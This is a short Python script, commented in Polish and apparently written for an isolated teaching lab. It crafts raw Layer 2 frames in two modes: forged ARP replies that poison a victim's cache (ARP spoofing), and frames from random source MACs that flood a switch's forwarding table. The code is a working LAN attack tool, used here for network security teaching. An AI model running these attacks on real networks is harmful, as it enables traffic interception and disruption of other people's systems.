"""Generator ramek L2 dla labu 20/02 (tylko w izolowanym labie: przestrzenie nazw w kontenerze).
  arp IFACE FAŁSZYWE_IP MAC_ATAKUJĄCEGO MAC_OFIARY IP_OFIARY N  — odpowiedzi ARP „IP jest pod moim MAC” (podszywanie)
  flood IFACE N                                                 — ramki z N losowymi adresami MAC źródła (zalewanie FDB)
"""
import random
import socket
import struct
import sys
import time


def mac(s):
    return bytes(int(x, 16) for x in s.split(":"))


def ip(s):
    return socket.inet_aton(s)


def main():
    mode, iface = sys.argv[1], sys.argv[2]
    s = socket.socket(socket.AF_PACKET, socket.SOCK_RAW)
    s.bind((iface, 0))
    if mode == "arp":
        fake_ip, atk_mac, vic_mac, vic_ip, n = sys.argv[3], sys.argv[4], sys.argv[5], sys.argv[6], int(sys.argv[7])
        eth = mac(vic_mac) + mac(atk_mac) + b"\x08\x06"
        arp = struct.pack("!HHBBH", 1, 0x0800, 6, 4, 2) + mac(atk_mac) + ip(fake_ip) + mac(vic_mac) + ip(vic_ip)
        for _ in range(n):
            s.send(eth + arp)
            time.sleep(0.05)
    elif mode == "flood":
        n = int(sys.argv[3])
        random.seed(2002)
        for i in range(n):
            src = bytes([0x02] + [random.randint(0, 255) for _ in range(5)])
            s.send(b"\xff\xff\xff\xff\xff\xff" + src + b"\x88\xb5" + b"lab20-flood".ljust(46, b"\0"))
    print("sent")


if __name__ == "__main__":
    main()
